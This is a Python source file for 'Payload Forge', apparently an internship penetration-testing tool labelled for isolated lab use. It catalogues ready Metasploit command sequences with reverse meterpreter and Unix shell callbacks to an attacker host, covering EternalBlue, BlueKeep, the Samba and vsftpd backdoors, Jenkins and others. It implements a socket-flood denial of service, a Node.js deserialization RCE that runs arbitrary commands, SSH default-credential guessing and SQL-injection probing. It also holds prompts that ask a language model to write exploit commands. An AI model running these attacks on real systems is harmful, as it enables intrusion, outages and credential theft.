"""
engine.py — Payload Forge core (framework-agnostic)
---------------------------------------------------
All attack logic lives here, decoupled from any UI. Every function takes an
explicit `cfg` dict instead of reading global/session state, so the same engine
drives the Flask API backend, the Streamlit console, or a batch script.

cfg keys (all optional — defaults applied):
  live, rhost, lhost, lport, rpc_host, rpc_port, msf_pass,
  api_url, api_key, model, node_port, node_cmd, dos_port, dos_seconds, dos_workers

AUTHORIZED, ISOLATED LAB ONLY.
Author: Shikha S | Internship project — Phase 2
"""
import time
import base64
import socket

DEFAULTS = {
    "live": False,
    "rhost": "192.168.56.10",
    "lhost": "192.168.56.102",
    "lport": "4444",
    "rpc_host": "127.0.0.1",
    "rpc_port": 55553,
    "msf_pass": "msf123",
    "api_url": "https://router.huggingface.co/v1/chat/completions",
    "api_key": "",
    "model": "DeepHat/DeepHat-V1-7B:featherless-ai",
    "node_port": "3000",
    "node_cmd": "whoami",
    "dos_port": "3389",
    "dos_seconds": 8,
    "dos_workers": 150,
    "target_os": "Windows Server 2008 R2 (x64)",
    "autocorrect": True,
    "smb_user": "",
    "smb_pass": "",
    "sqli_url": "",
}


def cfg_get(cfg, key):
    v = (cfg or {}).get(key)
    return DEFAULTS[key] if v in (None, "") else v


def _fill(s, t, a, lport):
    return (str(s).replace("{t}", str(t)).replace("{a}", str(a))
            .replace("{lport}", str(lport)))


# ---------------------------------------------------------------------------
# Vulnerability catalogue (shared with the Streamlit app)
# ---------------------------------------------------------------------------
VULNS = {
    "EternalBlue — SMBv1 RCE": {
        "cve": "CVE-2017-0144", "service": "SMBv1 / TCP 445", "kind": "metasploit",
        "status": "ready", "rport": "445",
        "scanner": "auxiliary/scanner/smb/smb_ms17_010", "scan_marker": "VULNERABLE",
        "module": "exploit/windows/smb/ms17_010_eternalblue",
        "payload": "windows/x64/meterpreter/reverse_tcp", "destructive": False,
        "desc": "SMBv1 server in Microsoft Windows lets remote attackers execute "
                "arbitrary code via crafted packets — classic Windows SMB RCE.",
        "prompt": ("You are a penetration-testing assistant for an AUTHORIZED, isolated lab. "
                   "Produce the exact Metasploit msfconsole commands to exploit {cve} ({desc}). "
                   "Target RHOSTS={t}, SMB port 445, x64 Windows. Attacker LHOST={a}, LPORT={lport}, "
                   "x64 meterpreter reverse_tcp. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/windows/smb/ms17_010_eternalblue\nset DefangedMode false\nset RHOSTS {t}\nset RPORT 445\n"
                      "set PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST {a}\n"
                      "set LPORT {lport}\ncheck\nrun"),
        "verify": [("exploit module", "ms17_010_eternalblue"), ("meterpreter payload", "meterpreter"),
                   ("target host", "{t}"), ("callback host", "{a}")],
    },
    "BlueKeep — RDP RCE": {
        "cve": "CVE-2019-0708", "service": "RDP / TCP 3389", "kind": "metasploit",
        "status": "wired", "rport": "3389",
        "scanner": "auxiliary/scanner/rdp/cve_2019_0708_bluekeep", "scan_marker": "VULNERABLE",
        "module": "exploit/windows/rdp/cve_2019_0708_bluekeep_rce",
        "payload": "windows/x64/meterpreter/reverse_tcp", "destructive": True,
        "desc": "Pre-auth remote code execution in Remote Desktop Services (RDP). "
                "Scanner detection is safe; the RCE module can BSOD the target.",
        "prompt": ("AUTHORIZED isolated lab. For {cve} ({desc}) on RHOSTS={t}, RDP port 3389: "
                   "first the Metasploit scanner module to safely CONFIRM the host is vulnerable, "
                   "then (noting BSOD risk) the RCE module with LHOST={a}, LPORT={lport}, "
                   "target index for a VirtualBox VM. Return ONLY msfconsole commands, one per line."),
        "reference": ("use auxiliary/scanner/rdp/cve_2019_0708_bluekeep\nset RHOSTS {t}\nrun\n"
                      "# if VULNERABLE and BSOD risk accepted:\n"
                      "use exploit/windows/rdp/cve_2019_0708_bluekeep_rce\nset RHOSTS {t}\n"
                      "set PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST {a}\n"
                      "set LPORT {lport}\nset target 2\nexploit"),
        "verify": [("rdp cve 0708", "0708"), ("target host", "{t}"), ("rdp/bluekeep", "bluekeep")],
    },
    "ElasticSearch — Dynamic Script RCE": {
        "cve": "CVE-2014-3120", "service": "ElasticSearch / TCP 9200", "kind": "metasploit",
        "status": "wired", "rport": "9200", "scanner": None, "scan_marker": "",
        "module": "exploit/multi/elasticsearch/script_mvel_rce",
        "payload": "java/meterpreter/reverse_tcp", "destructive": False,
        "desc": "ElasticSearch before 1.2 ships with dynamic scripting (MVEL) enabled by default, "
                "allowing remote code execution via a crafted search request. Matches this lab's ES 1.1.1.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit "
                   "{cve} ({desc}) on RHOSTS={t}, port 9200, using a java meterpreter reverse_tcp "
                   "payload back to LHOST={a}, LPORT={lport}. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/multi/elasticsearch/script_mvel_rce\nset RHOSTS {t}\n"
                      "set RPORT 9200\nset PAYLOAD java/meterpreter/reverse_tcp\nset LHOST {a}\n"
                      "set LPORT {lport}\nexploit"),
        "verify": [("es module", "script_mvel_rce"), ("port 9200", "9200"), ("target host", "{t}")],
    },
    "Connection-Exhaustion DoS (Python)": {
        "cve": "N/A (resource-exhaustion)", "service": "any TCP port", "kind": "python",
        "status": "wired", "runner": "dos", "py_port_key": "dos_port",
        "module": "payloads/dos_flood.py", "payload": "Python socket flood", "destructive": True,
        "desc": "Non-Metasploit Python payload: opens many concurrent sockets to exhaust the "
                "target service's connection capacity, measuring latency before / under / after load.",
        "prompt": ("AUTHORIZED isolated lab. Write a Python 3 script (standard library only) that "
                   "performs a connection-exhaustion denial-of-service against {t} on a chosen TCP "
                   "port: open many concurrent sockets, hold them, and measure the target's response "
                   "latency before, during and after. Return ONLY the Python code."),
        "reference": ("# Python connection-exhaustion DoS against {t} (no Metasploit)\n"
                      "# opens many TCP sockets and holds them, measuring latency before/under/after\n"
                      "python3 payloads/dos_flood.py --target {t} --port 3389 --seconds 8 --workers 150"),
        "verify": [("python", "python"), ("socket flood", "socket"), ("target host", "{t}")],
    },
    "MS12-020 — RDP Crash DoS (BSOD)": {
        "cve": "CVE-2012-0152", "service": "RDP / TCP 3389", "kind": "msf_dos",
        "status": "wired", "rport": "3389",
        "scanner": "auxiliary/scanner/rdp/ms12_020_check", "scan_marker": "VULNERABLE",
        "module": "auxiliary/dos/windows/rdp/ms12_020_maxchannelids",
        "payload": "", "destructive": True,
        "desc": "Sends a malformed MaxChannelIDs RDP PDU that crashes the Remote Desktop service "
                "and triggers a Blue Screen of Death on unpatched Windows 7 / Server 2008. The target "
                "goes fully unreachable and must be rebooted — a genuine, visible denial of service.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to run the "
                   "MS12-020 RDP denial-of-service ({cve}) against RHOST={t} on RDP port 3389 using "
                   "auxiliary/dos/windows/rdp/ms12_020_maxchannelids. Return ONLY msfconsole commands."),
        "reference": ("use auxiliary/dos/windows/rdp/ms12_020_maxchannelids\nset RHOST {t}\n"
                      "set RPORT 3389\nrun"),
        "verify": [("ms12-020 module", "ms12_020"), ("rdp dos", "maxchannelids"), ("target host", "{t}")],
    },
    "Node.js Deserialization RCE (Python)": {
        "cve": "CVE-2017-5941", "service": "HTTP / Node app port", "kind": "python",
        "status": "wired", "runner": "node", "py_port_key": "node_port",
        "module": "payloads/node_serialize_exploit.py", "payload": "Python RCE exploit", "destructive": False,
        "desc": "Non-Metasploit Python payload: insecure deserialization in node-serialize lets an "
                "attacker run OS commands via a crafted base64 cookie — demonstrated on a vulnerable Node app.",
        "prompt": ("AUTHORIZED isolated lab. Write a Python 3 exploit for {cve} (Node.js node-serialize "
                   "insecure deserialization) against http://{t}:3000 : build a base64 node-serialize "
                   "payload with an immediately-invoked function that runs a shell command via "
                   "child_process.exec and writes the output to a file the app serves, then fetch that "
                   "file to prove RCE. Return ONLY the Python code."),
        "reference": ("# Node.js insecure deserialization RCE against {t} - CVE-2017-5941 (no Metasploit)\n"
                      "# payload: node-serialize IIFE calling child_process.exec, output read back\n"
                      "python3 payloads/node_serialize_exploit.py --target {t} --port 3000 --cmd whoami"),
        "verify": [("node-serialize", "serialize"), ("child_process", "child_process"),
                   ("target host", "{t}")],
    },

    "Jenkins — Script Console RCE": {
        "cve": "N/A (unauth script console)", "service": "Jenkins / TCP 8484", "kind": "metasploit",
        "status": "wired", "rport": "8484", "scanner": None, "scan_marker": "",
        "module": "exploit/multi/http/jenkins_script_console",
        "payload": "windows/meterpreter/reverse_tcp", "destructive": False,
        "desc": "Jenkins exposes a Groovy Script Console with no authentication, letting anyone run "
                "arbitrary code on the server — a misconfiguration RCE, not a memory bug.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit the "
                   "unauthenticated Jenkins Groovy script console on RHOSTS={t}, port 8484, Windows target, "
                   "with a windows meterpreter reverse_tcp payload to LHOST={a}, LPORT={lport}. "
                   "Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/multi/http/jenkins_script_console\nset RHOSTS {t}\nset RPORT 8484\n"
                      "set TARGETURI /\nset target 0\nset PAYLOAD windows/meterpreter/reverse_tcp\n"
                      "set LHOST {a}\nset LPORT {lport}\nexploit"),
        "verify": [("jenkins module", "jenkins_script_console"), ("port 8484", "8484"),
                   ("target host", "{t}")],
    },

    "Samba usermap_script — Command Injection (MS2)": {
        "cve": "CVE-2007-2447", "service": "Samba / TCP 139,445", "kind": "metasploit",
        "status": "ready", "rport": "445", "scanner": None, "scan_marker": "",
        "module": "exploit/multi/samba/usermap_script",
        "payload": "cmd/unix/reverse", "destructive": False,
        "desc": "Samba 3.0.20-3.0.25rc3 passes an unsanitised username straight to /bin/sh when the "
                "'username map script' option is on, giving remote command execution as root. "
                "Confirmed landing root on this lab's Metasploitable 2.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit {cve} "
                   "({desc}) on RHOSTS={t} (Samba, ports 139/445), payload cmd/unix/reverse back to "
                   "LHOST={a}, LPORT={lport}. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/multi/samba/usermap_script\nset RHOSTS {t}\n"
                      "set PAYLOAD cmd/unix/reverse\nset LHOST {a}\nset LPORT {lport}\nexploit"),
        "verify": [("samba module", "usermap_script"), ("unix reverse payload", "cmd/unix/reverse"),
                   ("target host", "{t}"), ("callback host", "{a}")],
    },
    "vsftpd 2.3.4 Backdoor (MS2)": {
        "cve": "CVE-2011-2523", "service": "FTP / TCP 21", "kind": "metasploit",
        "status": "wired", "rport": "21", "scanner": None, "scan_marker": "",
        "module": "exploit/unix/ftp/vsftpd_234_backdoor",
        "payload": "cmd/unix/interact", "destructive": False,
        "desc": "A backdoor was slipped into the vsftpd 2.3.4 source: a ':)' smiley in the FTP username "
                "opens a root shell on TCP 6200. A classic supply-chain backdoor on Metasploitable 2.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit {cve} "
                   "({desc}) on RHOSTS={t} (vsftpd, port 21). No reverse handler is needed — the backdoor "
                   "binds a root shell on 6200. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/unix/ftp/vsftpd_234_backdoor\nset RHOSTS {t}\nexploit"),
        "verify": [("vsftpd module", "vsftpd_234_backdoor"), ("target host", "{t}")],
    },
    "UnrealIRCd 3.2.8.1 Backdoor (MS2)": {
        "cve": "CVE-2010-2075", "service": "IRC / TCP 6667", "kind": "metasploit",
        "status": "wired", "rport": "6667", "scanner": None, "scan_marker": "",
        "module": "exploit/unix/irc/unreal_ircd_3281_backdoor",
        "payload": "cmd/unix/reverse", "destructive": False,
        "desc": "The UnrealIRCd 3.2.8.1 tarball was trojaned to run any command preceded by 'AB;' — a "
                "backdoored IRC daemon giving remote command execution. Present on Metasploitable 2.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit {cve} "
                   "({desc}) on RHOSTS={t} (UnrealIRCd, port 6667), payload cmd/unix/reverse to LHOST={a}, "
                   "LPORT={lport}. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/unix/irc/unreal_ircd_3281_backdoor\nset RHOSTS {t}\n"
                      "set PAYLOAD cmd/unix/reverse\nset LHOST {a}\nset LPORT {lport}\nexploit"),
        "verify": [("unrealircd module", "unreal_ircd_3281_backdoor"), ("target host", "{t}"),
                   ("callback host", "{a}")],
    },
    "distccd Command Execution (MS2)": {
        "cve": "CVE-2004-2687", "service": "distcc / TCP 3632", "kind": "metasploit",
        "status": "wired", "rport": "3632", "scanner": None, "scan_marker": "",
        "module": "exploit/unix/misc/distcc_exec",
        "payload": "cmd/unix/reverse", "destructive": False,
        "desc": "distcc's daemon, when not restricted to the local network, runs attacker-supplied "
                "compilation commands — remote command execution as the daemon user. On Metasploitable 2.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit {cve} "
                   "({desc}) on RHOSTS={t} (distcc, port 3632), payload cmd/unix/reverse to LHOST={a}, "
                   "LPORT={lport}. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/unix/misc/distcc_exec\nset RHOSTS {t}\n"
                      "set PAYLOAD cmd/unix/reverse\nset LHOST {a}\nset LPORT {lport}\nexploit"),
        "verify": [("distcc module", "distcc_exec"), ("target host", "{t}"), ("callback host", "{a}")],
    },
    "MS17-010 psexec — SMB RCE (Win7 x86 / auth)": {
        "cve": "CVE-2017-0144", "service": "SMBv1 / TCP 445", "kind": "metasploit",
        "status": "ready", "rport": "445",
        "scanner": "auxiliary/scanner/smb/smb_ms17_010", "scan_marker": "VULNERABLE",
        "module": "exploit/windows/smb/ms17_010_psexec",
        "payload": "windows/meterpreter/reverse_tcp", "destructive": False,
        "desc": "MS17-010 (EternalBlue family) on a 32-bit Windows 7 — eternalblue is x64-only, so this "
                "uses ms17_010_psexec, which lands SYSTEM once given valid SMB credentials (Windows blocks "
                "the anonymous named-pipe path). Set SMB user/password in the engagement config.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit {cve} on "
                   "a 32-bit Windows 7 at RHOSTS={t} using exploit/windows/smb/ms17_010_psexec (eternalblue "
                   "is x64-only), with an x86 payload windows/meterpreter/reverse_tcp to LHOST={a}, "
                   "LPORT={lport} and SMBUser/SMBPass set. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/windows/smb/ms17_010_psexec\nset RHOSTS {t}\n"
                      "set PAYLOAD windows/meterpreter/reverse_tcp\nset LHOST {a}\nset LPORT {lport}\n"
                      "set SMBUser <user>\nset SMBPass <pass>\ncheck\nrun"),
        "verify": [("psexec module", "ms17_010_psexec"), ("target host", "{t}"), ("callback host", "{a}")],
    },

    "FTP Anonymous Access — Misconfiguration (non-RCE)": {
        "cve": "N/A (misconfiguration)", "service": "FTP / TCP 21", "kind": "python",
        "status": "wired", "runner": "ftp_anon", "py_port_key": None,
        "module": "python · ftplib", "payload": "anonymous login", "destructive": False,
        "desc": "NON-RCE: the FTP server allows the 'anonymous' account to log in, exposing files to "
                "anyone on the network. A misconfiguration / unauthorized-access class, not code execution.",
        "prompt": ("AUTHORIZED isolated lab. Write a short Python 3 script (ftplib, standard library) that "
                   "connects to the FTP server on {t}:21, attempts an anonymous login, and if it succeeds "
                   "lists the readable directory as evidence. Return ONLY the Python code."),
        "reference": ("# Non-RCE: anonymous FTP access check against {t} (Python ftplib)\n"
                      "python3 -c \"import ftplib;f=ftplib.FTP('{t}');f.login();print(f.nlst())\""),
        "verify": [("python", "python"), ("ftp", "ftp"), ("anonymous", "anonymous")],
    },
    "Weak / Default SSH Credentials (non-RCE)": {
        "cve": "N/A (weak authentication)", "service": "SSH / TCP 22", "kind": "python",
        "status": "wired", "runner": "ssh_creds", "py_port_key": None,
        "module": "python · paramiko", "payload": "default credential check", "destructive": False,
        "desc": "NON-RCE: the host accepts well-known default credentials (e.g. msfadmin/msfadmin) over SSH. "
                "A weak-authentication class — unauthorized access through guessable logins, not code execution.",
        "prompt": ("AUTHORIZED isolated lab. Write a short Python 3 script (paramiko) that tries a small list "
                   "of well-known default SSH credentials against {t}:22 and reports which, if any, are "
                   "accepted. Return ONLY the Python code."),
        "reference": ("# Non-RCE: default-credential check against {t}:22 (Python paramiko)\n"
                      "# tries msfadmin/msfadmin, user/user, service/service, ... and reports valid logins"),
        "verify": [("python", "python"), ("ssh", "ssh"), ("credential", "credential")],
    },
    "SQL Injection — Data Exposure (non-RCE)": {
        "cve": "N/A (injection)", "service": "HTTP / web app", "kind": "python",
        "status": "wired", "runner": "sqli", "py_port_key": None,
        "module": "python · requests", "payload": "error / boolean SQLi", "destructive": False,
        "desc": "NON-RCE: a web parameter concatenates user input into a SQL query, so an injected quote "
                "breaks the query (or changes the response), exposing the database to data theft. An "
                "injection class. Set the vulnerable URL in the 'SQLi URL' config field.",
        "prompt": ("AUTHORIZED isolated lab. Write a short Python 3 script (requests) that tests a given URL "
                   "parameter for SQL injection by sending a single quote and classic true/false payloads, "
                   "detecting SQL error messages or response differences. Return ONLY the Python code."),
        "reference": ("# Non-RCE: SQL-injection detection against a web app on {t} (Python requests)\n"
                      "# sends a quote + ' OR '1'='1 / ' AND '1'='2 and checks for SQL errors or diffs"),
        "verify": [("python", "python"), ("sql", "sql"), ("injection", "inject")],
    },
    "NFS Export Disclosure — Info Disclosure (non-RCE)": {
        "cve": "N/A (information disclosure)", "service": "NFS / TCP 2049", "kind": "python",
        "status": "wired", "runner": "nfs", "py_port_key": None,
        "module": "showmount · nfs-common", "payload": "export enumeration", "destructive": False,
        "desc": "NON-RCE: the NFS server advertises world-readable exports to the network, leaking file "
                "shares that can be mounted without authorisation. An information-disclosure class.",
        "prompt": ("AUTHORIZED isolated lab. Show how to enumerate the NFS exports advertised by {t} using "
                   "showmount, and explain why exporting shares to the whole network is a disclosure risk."),
        "reference": ("# Non-RCE: NFS export disclosure against {t}\nshowmount -e {t}"),
        "verify": [("showmount", "showmount"), ("export", "export"), ("nfs", "nfs")],
    },
    "SMB Information Disclosure (Windows, non-RCE)": {
        "cve": "N/A (information disclosure)", "service": "SMB / TCP 445", "kind": "python",
        "status": "wired", "runner": "smb_info", "py_port_key": None,
        "module": "nmap · smb scripts", "payload": "SMB enumeration", "destructive": False,
        "desc": "NON-RCE: the Windows SMB service reveals the OS version, computer name and workgroup to an "
                "unauthenticated client, and often does not require SMB message signing (exposing it to relay "
                "attacks). Information-disclosure / misconfiguration class — the Windows (Win7 x86/x64) answer "
                "to 'show me something other than RCE'.",
        "prompt": ("AUTHORIZED isolated lab. Show how to enumerate a Windows host's SMB information "
                   "(OS, computer name, workgroup, signing policy) on {t}:445 using nmap's smb-os-discovery "
                   "and smb-security-mode scripts, and explain why that disclosure is a risk."),
        "reference": ("# Non-RCE: SMB info disclosure & signing check against {t}\n"
                      "nmap -p445 --script smb-os-discovery,smb-security-mode {t}"),
        "verify": [("nmap", "nmap"), ("smb", "smb"), ("discovery", "discovery")],
    },
}


def catalogue():
    """Public, JSON-safe view of the catalogue (no prompts/references)."""
    out = []
    for name, v in VULNS.items():
        out.append({"name": name, "cve": v["cve"], "service": v["service"],
                    "kind": v["kind"], "status": v["status"], "module": v["module"],
                    "payload": v["payload"], "destructive": v.get("destructive", False),
                    "desc": v["desc"]})
    return out


# ---------------------------------------------------------------------------
# Metasploit transport
# ---------------------------------------------------------------------------
def _msf_client(cfg):
    from pymetasploit3.msfrpc import MsfRpcClient
    return MsfRpcClient(cfg_get(cfg, "msf_pass"), server=cfg_get(cfg, "rpc_host"),
                        port=int(cfg_get(cfg, "rpc_port")), ssl=False)


def _console_run(client, cmds, max_wait=60, wait_session=False):
    try:
        _base_sess = len(client.sessions.list)
    except Exception:
        _base_sess = 0
    con = client.consoles.console()
    con.write("\n".join([c for c in cmds if c]) + "\n")
    data, stable = "", 0
    for _ in range(max_wait):
        time.sleep(1)
        r = con.read()
        data += r.get("data", "")
        try:
            if len(client.sessions.list) > _base_sess:
                # a session opened — flush a little more output, keep the console
                # (and its handler) alive one extra beat, then stop
                time.sleep(1)
                data += con.read().get("data", "")
                break
        except Exception:
            pass
        # when waiting for a session (exploit run), do NOT stop just because the
        # console went idle — the payload may still be connecting back. Only a new
        # session or the full timeout ends the wait.
        if not wait_session and not r.get("busy", False):
            stable += 1
            if stable >= 3:
                break
        elif r.get("busy", False):
            stable = 0
    try:
        con.destroy()
    except Exception:
        pass
    return data.strip()


# ---------------------------------------------------------------------------
# Python payload transport
# ---------------------------------------------------------------------------
def _probe(host, port, timeout=2.0):
    t0 = time.time()
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return True, round((time.time() - t0) * 1000, 1)
    except Exception:
        return False, None


def py_dos(t, cfg):
    port = cfg_get(cfg, "dos_port")
    dur = int(cfg_get(cfg, "dos_seconds"))
    workers = int(cfg_get(cfg, "dos_workers"))
    up0, ms0 = _probe(t, port)
    L = [f"[*] Python connection-exhaustion DoS -> {t}:{port}",
         "[*] baseline: " + (f"OPEN ({ms0} ms)" if up0 else "unreachable — service may be down")]
    if not up0:
        return "\n".join(L + ["[-] target port closed; nothing to exhaust"]), False, {"opened": 0, "port": port}
    socks, opened, refused = [], 0, 0
    t_end = time.time() + dur
    while time.time() < t_end and len(socks) < workers:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((t, int(port)))
            try:
                s.send(b"GET / HTTP/1.1\r\nHost: x\r\n")
            except Exception:
                pass
            socks.append(s)
            opened += 1
        except Exception:
            refused += 1
    up_load, ms_load = _probe(t, port, timeout=3)
    for s in socks:
        try:
            s.close()
        except Exception:
            pass
    time.sleep(1.5)
    up1, ms1 = _probe(t, port)
    degraded = (not up_load) or (ms_load and ms0 and ms_load > ms0 * 1.5)
    L.append(f"[*] flooded {opened} concurrent sockets over {dur}s ({refused} refused)")
    if not up_load:
        L.append("[+] under load: UNREACHABLE — service saturated")
    else:
        tag = f"(DEGRADED, {round(ms_load / ms0, 1)}x slower)" if degraded else "(nominal)"
        L.append(f"[+] under load: {ms_load} ms {tag}")
    L.append("[*] post-attack recovery: " + (f"OPEN ({ms1} ms)" if up1 else "still recovering"))
    return "\n".join(L), opened > 0, {"opened": opened, "port": port, "degraded": bool(degraded)}


def py_node_serialize(t, cfg):
    import requests
    port = cfg_get(cfg, "node_port")
    cmd = cfg_get(cfg, "node_cmd")
    base = f"http://{t}:{port}"
    L = [f"[*] Node.js insecure-deserialization RCE -> {base}  (CVE-2017-5941)"]
    js = ("_$$ND_FUNC$$_function(){require('child_process').exec('"
          + cmd + " > rce_proof.txt',function(e,so,se){});}()")
    cookie = base64.b64encode(('{"username":"' + js + '"}').encode()).decode()
    try:
        r0 = requests.get(base + "/", timeout=5)
        L.append(f"[*] target reachable: HTTP {r0.status_code}")
    except Exception as e:
        return "\n".join(L + [f"[-] target not reachable: {e}"]), False, {"port": port, "cmd": cmd}
    try:
        requests.get(base + "/", headers={"Cookie": "profile=" + cookie}, timeout=8)
        L.append("[*] sent crafted base64 'profile' cookie -> unserialize() triggers the IIFE")
        time.sleep(1.8)
        proof = requests.get(base + "/rce_proof.txt", timeout=5)
        if proof.status_code == 200 and proof.text.strip():
            out = proof.text.strip()
            L += [f"[+] REMOTE CODE EXECUTION confirmed — output of '{cmd}':",
                  "    " + out.replace("\n", "\n    ")]
            return "\n".join(L), True, {"port": port, "cmd": cmd, "result": out}
        L.append(f"[-] no proof file returned (HTTP {proof.status_code}) — is the vulnerable app running?")
        return "\n".join(L), False, {"port": port, "cmd": cmd}
    except Exception as e:
        return "\n".join(L + [f"[-] exploit error: {e}"]), False, {"port": port, "cmd": cmd}


def py_ftp_anon(t, cfg):
    """Non-RCE: anonymous FTP access (misconfiguration / unauthorized access)."""
    import ftplib
    L = [f"[*] FTP anonymous-access check -> {t}:21  (class: misconfiguration / unauthorized access)"]
    try:
        f = ftplib.FTP()
        f.connect(t, 21, timeout=8)
        f.login()  # anonymous
        L.append("[+] anonymous login ACCEPTED (username: anonymous)")
        try:
            files = f.nlst()
            L.append(f"[+] readable directory — {len(files)} entries: " + ", ".join(files[:15]))
        except Exception:
            L.append("[*] logged in; listing not permitted")
        try:
            f.quit()
        except Exception:
            pass
        return "\n".join(L), True, {"access": "anonymous", "vclass": "misconfiguration / info disclosure"}
    except ftplib.error_perm as e:
        return "\n".join(L + [f"[-] anonymous login rejected: {e}"]), False, {"vclass": "misconfiguration"}
    except Exception as e:
        return "\n".join(L + [f"[-] FTP not reachable: {e}"]), False, {}


def py_ssh_creds(t, cfg):
    """Non-RCE: weak/default SSH credentials (weak authentication)."""
    L = [f"[*] SSH default-credential check -> {t}:22  (class: weak authentication)"]
    try:
        import paramiko
    except Exception:
        return "\n".join(L + ["[-] paramiko not installed on this host — run: pip install paramiko"]), False, {}
    import logging
    logging.getLogger("paramiko").setLevel(logging.CRITICAL)
    creds = [("msfadmin", "msfadmin"), ("user", "user"), ("service", "service"),
             ("root", "root"), ("admin", "admin")]
    found = []
    for u, p in creds:
        try:
            cli = paramiko.SSHClient()
            cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            cli.connect(t, port=22, username=u, password=p, timeout=6,
                        allow_agent=False, look_for_keys=False, banner_timeout=8)
            found.append(f"{u}:{p}")
            L.append(f"[+] VALID credentials: {u} / {p}")
            try:
                _, so, _ = cli.exec_command("id", timeout=5)
                L.append("    $ id -> " + so.read().decode().strip())
            except Exception:
                pass
            cli.close()
        except paramiko.AuthenticationException:
            L.append(f"[-] {u}:{p} rejected")
        except Exception as e:
            L.append(f"[-] {u}:{p} error: {str(e)[:60]}")
    ok = len(found) > 0
    if ok:
        L.append(f"[+] {len(found)} weak credential pair(s) accepted — the host allows default logins")
    return "\n".join(L), ok, {"found": found, "vclass": "weak authentication"}


def py_sqli(t, cfg):
    """Non-RCE: SQL injection detection (injection / data exposure)."""
    import requests
    url = (cfg_get(cfg, "sqli_url") or "").strip() or (
        f"http://{t}/mutillidae/index.php?page=user-info.php&username=1&password=1"
        "&user-info-php-submit-button=View+Account+Details")
    L = [f"[*] SQL-injection check (class: injection / data exposure)",
         f"[*] target URL: {url[:100]}"]
    sql_errs = ["sql syntax", "mysql_fetch", "you have an error in your sql", "ora-0",
                "odbc", "sqlite", "pg_query", "unclosed quotation", "quoted string not properly"]
    try:
        base = requests.get(url, timeout=8).text.lower()
        inj = requests.get(url + "'", timeout=8).text.lower()
        hit = [e for e in sql_errs if (e in inj and e not in base)]
        if hit:
            L += ["[+] a single quote triggered a SQL error -> parameter is INJECTABLE",
                  f"    database error leaked: '{hit[0]}'",
                  "[+] an attacker could now extract data (users, password hashes) via UNION/blind SQLi"]
            return "\n".join(L), True, {"injectable": True, "indicator": hit[0],
                                        "vclass": "injection (data exposure)"}
        tv = requests.get(url + "' OR '1'='1", timeout=8).text
        fv = requests.get(url + "' AND '1'='2", timeout=8).text
        if abs(len(tv) - len(fv)) > 40:
            L += ["[+] boolean-based difference (TRUE vs FALSE payload) -> likely INJECTABLE",
                  f"    true-response {len(tv)} bytes vs false-response {len(fv)} bytes"]
            return "\n".join(L), True, {"injectable": True, "indicator": "boolean-based",
                                        "vclass": "injection (data exposure)"}
        L.append("[-] no injection indicator at this URL — set the correct vulnerable URL in 'SQLi URL' config")
        return "\n".join(L), False, {"vclass": "injection"}
    except Exception as e:
        return "\n".join(L + [f"[-] request failed: {e}  (is the web app up? set SQLi URL in config)"]), False, {}


def py_nfs(t, cfg):
    """Non-RCE: NFS export disclosure (information disclosure)."""
    import subprocess, shutil
    L = [f"[*] NFS export disclosure -> {t}  (class: information disclosure)"]
    if not shutil.which("showmount"):
        return "\n".join(L + ["[-] showmount not installed — run: sudo apt install nfs-common"]), False, {}
    try:
        p = subprocess.run(["showmount", "-e", str(t)], capture_output=True, text=True, timeout=20)
        out = (p.stdout or p.stderr or "").strip()
        exports = [ln for ln in out.splitlines()[1:] if ln.strip()]
        if exports:
            L.append("[+] NFS shares exported to the network:")
            L += ["    " + e for e in exports]
            L.append("[+] world-readable exports can leak files / enable unauthorized mounts")
            return "\n".join(L), True, {"exports": exports, "vclass": "information disclosure"}
        L.append("[-] no NFS exports visible (or NFS not running): " + out[:120])
        return "\n".join(L), False, {"vclass": "information disclosure"}
    except Exception as e:
        return "\n".join(L + [f"[-] showmount failed: {e}"]), False, {}


def py_smb_info(t, cfg):
    """Non-RCE: SMB information disclosure & signing misconfiguration (Windows)."""
    import subprocess, shutil
    L = [f"[*] SMB information disclosure -> {t}:445  (class: information disclosure / misconfiguration)"]
    if not shutil.which("nmap"):
        return "\n".join(L + ["[-] nmap not installed — run: sudo apt install nmap"]), False, {}
    try:
        p = subprocess.run(["nmap", "-p445", "--script",
                            "smb-os-discovery,smb-security-mode,smb2-security-mode", str(t)],
                           capture_output=True, text=True, timeout=120)
        out = (p.stdout or p.stderr or "").strip()
        keys = ["os:", "computer name:", "netbios computer name:", "domain name:",
                "workgroup:", "system time:", "message signing", "message_signing"]
        hits = [ln.strip() for ln in out.splitlines() if any(k in ln.lower() for k in keys)]
        if hits:
            L.append("[+] the SMB service disclosed system details to an UNAUTHENTICATED client:")
            L += ["    " + h for h in hits]
            if any("signing" in h.lower() and ("disabled" in h.lower() or "not required" in h.lower()) for h in hits):
                L.append("[+] SMB message signing is NOT required -> the host is exposed to SMB relay attacks (misconfiguration)")
            return "\n".join(L), True, {"disclosed": hits, "vclass": "information disclosure / misconfiguration"}
        L += ["[-] no SMB details disclosed (host down, 445 filtered, or scripts blocked)", out[:300]]
        return "\n".join(L), False, {"vclass": "information disclosure"}
    except Exception as e:
        return "\n".join(L + [f"[-] nmap SMB scan failed: {e}"]), False, {}


